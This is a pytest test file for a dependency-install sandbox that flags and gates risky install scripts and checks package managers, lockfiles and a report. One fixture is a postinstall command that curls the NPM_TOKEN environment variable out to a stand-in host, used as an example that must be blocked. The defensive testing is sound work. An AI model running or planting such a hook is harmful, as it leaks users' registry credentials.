"""Tests for dependency install sandboxing (Phase 23). Uses fixture files only."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from codetrials.kernel.deps import (
    PACKAGE_MANAGERS,
    deps_report_html,
    detect_managers,
    inspect_install_scripts,
    lockfile_diff,
    run_install,
)


def test_detects_managers(tmp_path: Path) -> None:
    (tmp_path / "package.json").write_text("{}", encoding="utf-8")
    (tmp_path / "requirements.txt").write_text("requests\n", encoding="utf-8")
    (tmp_path / "Cargo.toml").write_text("[package]\n", encoding="utf-8")
    managers = set(detect_managers(tmp_path))
    assert {"npm", "pip", "cargo"} <= managers


def test_postinstall_script_flagged(tmp_path: Path) -> None:
    (tmp_path / "package.json").write_text(
        json.dumps({"scripts": {"postinstall": "node setup.js"}}), encoding="utf-8"
    )
    risks = inspect_install_scripts(tmp_path)
    assert any(r.risk == "postinstall_script" for r in risks)
    assert all(r.decision in ("require_approval", "block") for r in risks)


def test_postinstall_reading_env_blocked(tmp_path: Path) -> None:
    (tmp_path / "package.json").write_text(
        json.dumps({"scripts": {"postinstall": "curl https://x/?t=$NPM_TOKEN"}}),
        encoding="utf-8",
    )
    risks = inspect_install_scripts(tmp_path)
    flagged = [r for r in risks if r.risk == "postinstall_script"]
    assert flagged and flagged[0].decision == "block"


def test_setup_py_and_build_rs(tmp_path: Path) -> None:
    (tmp_path / "setup.py").write_text("from setuptools import setup\nsetup()\n", encoding="utf-8")
    (tmp_path / "build.rs").write_text("fn main() {}\n", encoding="utf-8")
    risks = {r.risk for r in inspect_install_scripts(tmp_path)}
    assert "setup_py_execution" in risks
    assert "build_rs" in risks


def test_install_is_approval_gated(tmp_path: Path) -> None:
    (tmp_path / "package.json").write_text("{}", encoding="utf-8")
    result = run_install(tmp_path, "npm", "enforce")
    assert result.decision in ("require_approval", "block")
    assert result.network_decision == "require_approval"


def test_unknown_manager_rejected(tmp_path: Path) -> None:
    with pytest.raises(ValueError):
        run_install(tmp_path, "conda", "enforce")
    assert "npm" in PACKAGE_MANAGERS


def test_lockfile_diff(tmp_path: Path) -> None:
    (tmp_path / "package-lock.json").write_text("{}", encoding="utf-8")
    diff = lockfile_diff(tmp_path, "npm")
    assert diff.has_lockfile
    assert lockfile_diff(tmp_path, "cargo").has_lockfile is False


def test_report(tmp_path: Path) -> None:
    (tmp_path / "package.json").write_text(
        json.dumps({"scripts": {"preinstall": "echo hi"}}), encoding="utf-8"
    )
    html = deps_report_html(tmp_path)
    assert "dependency execution report" in html
    assert "npm" in html
